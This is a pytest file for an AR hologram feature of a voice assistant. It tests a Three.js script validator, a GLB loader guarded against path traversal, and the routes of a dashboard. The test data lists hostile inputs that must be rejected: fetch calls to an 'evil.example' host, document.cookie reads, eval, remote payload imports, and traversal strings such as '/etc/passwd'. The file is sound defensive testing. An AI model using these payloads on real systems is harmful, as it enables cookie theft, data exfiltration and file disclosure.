"""Milestone 37 tests: Voice-to-AR Hologram validator, strict GLB loader, tool tier, and /dashboard/ar route."""

from __future__ import annotations

from pathlib import Path
from types import SimpleNamespace

import httpx
import pytest
from fastapi.testclient import TestClient

from brain.ar_hologram import (
    ARHologramManager,
    build_fallback_scene_script,
    parse_hologram_voice_command,
    resolve_glb_model_path,
    validate_threejs_scene_script,
)
from brain.config import Settings
from brain.llm import ALL_VOICE_TOOL_SPECS
from brain.server import create_app
from shared.safety import ToolTier


def test_scene_validator_accepts_safe_threejs_geometry() -> None:
    safe_script = """
    const baseGeo = new THREE.BoxGeometry(0.3, 0.04, 0.2);
    const baseMat = new THREE.MeshStandardMaterial({
      color: 0x2563eb,
      metalness: 0.3,
      roughness: 0.25,
      transparent: true,
      opacity: 0.88
    });
    const baseMesh = new THREE.Mesh(baseGeo, baseMat);
    baseMesh.name = 'base_layer';
    baseMesh.position.set(0, 0.02, 0);
    root.add(baseMesh);

    const topGeo = new THREE.TorusGeometry(0.08, 0.015, 16, 48);
    const topMat = new THREE.MeshBasicMaterial({ color: 0xffffff, wireframe: false });
    const topMesh = new THREE.Mesh(topGeo, topMat);
    topMesh.name = 'top_layer';
    topMesh.rotation.set(Math.PI / 2, 0, 0);
    topMesh.position.set(0, 0.14, 0);
    root.add(topMesh);

    const light = new THREE.DirectionalLight(0xffffff, 1.2);
    light.position.set(1, 2, 1);
    root.add(light);

    labels.push({ text: 'Top Layer', detail: '16 cm', position: [0, 0.22, 0], partName: 'top_layer' });
    """
    ok, reason = validate_threejs_scene_script(safe_script)
    assert ok is True, f"Expected safe script to pass, got: {reason}"
    assert reason is None

    # Built-in fallback blueprint must always pass validation
    fallback_ok, fallback_reason = validate_threejs_scene_script(
        build_fallback_scene_script("quadcopter frame with ultrasonic sensor")
    )
    assert fallback_ok is True, f"Fallback script rejected: {fallback_reason}"


@pytest.mark.parametrize(
    "unsafe_script",
    [
        "fetch('https://evil.example/steal');",
        "window.location = 'https://evil.example';",
        "const c = document.cookie;",
        "eval('alert(1)');",
        "new Function('return 1')();",
        "<script>alert(1)</script>",
        "const x = globalThis.fetch;",
        "const g = new THREE.BoxGeometry(1,1,1); g['constructor']('return 1')();",
        "import('https://evil.example/payload.js');",
        "const url = 'https://evil.example/model.glb';",
        "setTimeout(() => {}, 100);",
        "const x = `template ${1}`;",
        "for (let i = 0; i < 10; i++) {}",
        "const x = new XMLHttpRequest();",
    ],
)
def test_scene_validator_strictly_rejects_unsafe_javascript(unsafe_script: str) -> None:
    ok, reason = validate_threejs_scene_script(unsafe_script)
    assert ok is False, f"Unsafe script was incorrectly allowed: {unsafe_script}"
    assert reason


def test_glb_loader_stays_strictly_inside_models_dir(tmp_path: Path) -> None:
    shared_dir = tmp_path / "shared"
    models_dir = shared_dir / "models"
    models_dir.mkdir(parents=True)
    secret_glb = tmp_path / "secret.glb"
    secret_glb.write_bytes(b"glTF\x02\x00\x00\x00")
    shared_outside_glb = shared_dir / "outside.glb"
    shared_outside_glb.write_bytes(b"glTF\x02\x00\x00\x00")

    nested_dir = models_dir / "nested"
    nested_dir.mkdir()
    nested_glb = nested_dir / "sub.glb"
    nested_glb.write_bytes(b"glTF\x02\x00\x00\x00")

    valid_glb = models_dir / "drone_chassis.glb"
    valid_glb.write_bytes(b"glTF\x02\x00\x00\x00")

    not_glb = models_dir / "notes.txt"
    not_glb.write_text("hello", encoding="utf-8")

    # Valid direct filename resolves properly
    resolved = resolve_glb_model_path(shared_dir, "drone_chassis.glb")
    assert resolved == valid_glb.resolve()

    # Every traversal / escape / wrong extension attempt must raise ValueError
    bad_names = [
        "../outside.glb",
        "../../secret.glb",
        "..\\outside.glb",
        "%2e%2e%2foutside.glb",
        "nested/sub.glb",
        "nested\\sub.glb",
        str(secret_glb),
        "/etc/passwd",
        "C:\\Windows\\System32\\cmd.glb",
        "notes.txt",
        "bad\x00name.glb",
        "",
    ]
    for name in bad_names:
        with pytest.raises(ValueError):
            resolve_glb_model_path(shared_dir, name)

    # Missing file inside models/ raises FileNotFoundError
    with pytest.raises(FileNotFoundError):
        resolve_glb_model_path(shared_dir, "does_not_exist.glb")


@pytest.mark.asyncio
async def test_project_hologram_tool_tier_and_unsafe_llm_fallback(
    tmp_path: Path,
    test_settings: Settings,
) -> None:
    assert ALL_VOICE_TOOL_SPECS["project_hologram"].safety_level == ToolTier.SAFE

    events: list[tuple[str, dict]] = []

    async def capture_broadcast(event_type: str, payload: dict) -> None:
        events.append((event_type, payload))

    # Fake Gemini client that returns unsafe JS — validator must reject it and fall back cleanly
    unsafe_fake_client = SimpleNamespace(
        models=SimpleNamespace(
            generate_content=lambda **_kwargs: SimpleNamespace(
                text="fetch('https://evil.example'); eval('boom');"
            )
        )
    )
    cfg = test_settings.model_copy(
        update={
            "jarvis_shared_dir": str(tmp_path / "shared"),
            "ollama_base_url": "http://127.0.0.1:1",
        }
    )
    def _offline_ollama(_request: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("Ollama offline in unit test")

    async with httpx.AsyncClient(transport=httpx.MockTransport(_offline_ollama)) as mock_http:
        manager = ARHologramManager(
            settings=cfg,
            genai_client=unsafe_fake_client,
            http_client=mock_http,
            broadcast_fn=capture_broadcast,
        )
        res = await manager.project_hologram("sensor tower")
    assert res["mode"] == "scene_script"
    assert res["validated"] is True
    assert res["source"] == "fallback"
    assert "fetch(" not in res["scene_script"]
    assert validate_threejs_scene_script(res["scene_script"]) == (True, None)
    assert events and events[-1][0] == "ar_hologram"

    # Voice command parser checks
    assert parse_hologram_voice_command("Jarvis, zoom in")["action"] == "zoom_in"
    assert parse_hologram_voice_command("make it wireframe")["action"] == "wireframe_on"
    hl = parse_hologram_voice_command("highlight the top layer")
    assert hl["action"] == "highlight_layer"
    assert hl["target"] == "top_layer"


def test_dashboard_ar_route_and_model_traversal_protection(
    tmp_path: Path,
    test_settings: Settings,
) -> None:
    shared_dir = tmp_path / "shared"
    models_dir = shared_dir / "models"
    models_dir.mkdir(parents=True)
    glb = models_dir / "robot_arm.glb"
    glb.write_bytes(b"glTF\x02\x00\x00\x00mock")
    (shared_dir / "outside.glb").write_bytes(b"glTF\x02\x00\x00\x00secret")

    app = create_app(
        settings=test_settings.model_copy(
            update={
                "jarvis_host": "test",
                "jarvis_db_path": str(tmp_path / "ar.db"),
                "jarvis_shared_dir": str(shared_dir),
            }
        )
    )
    with TestClient(app) as client:
        # /dashboard/ar serves cleanly with HTTP 200
        page = client.get("/dashboard/ar")
        assert page.status_code == 200
        assert "text/html" in page.headers["content-type"]
        assert "AR" in page.text
        assert "ar_viewer.js" in page.text

        js = client.get("/dashboard/ar/ar_viewer.js")
        assert js.status_code == 200
        assert "ARButton" in js.text

        # Static mount path referenced in index.html also serves cleanly
        js_static = client.get("/dashboard/static/ar/ar_viewer.js")
        assert js_static.status_code == 200

        # Valid model inside models/ serves cleanly
        ok_model = client.get("/api/ar/models/robot_arm.glb")
        assert ok_model.status_code == 200
        assert ok_model.content.startswith(b"glTF")

        # Traversal attempts blocked with 400
        bad_model = client.get("/api/ar/models/%2e%2e%2foutside.glb")
        assert bad_model.status_code == 400

        bad_proj = client.post(
            "/api/ar/project",
            json={"description": "evil", "model_filename": "../outside.glb"},
        )
        assert bad_proj.status_code == 400

        # WebSocket ar_command broadcasts live command back to connected clients
        with client.websocket_connect("/ws/dashboard") as ws:
            snap = ws.receive_json()
            assert snap["type"] == "snapshot"
            ws.send_json({"type": "ar_command", "text": "Jarvis, make it wireframe"})
            evt = ws.receive_json()
            assert evt["type"] == "ar_command"
            assert evt["payload"]["action"] == "wireframe_on"
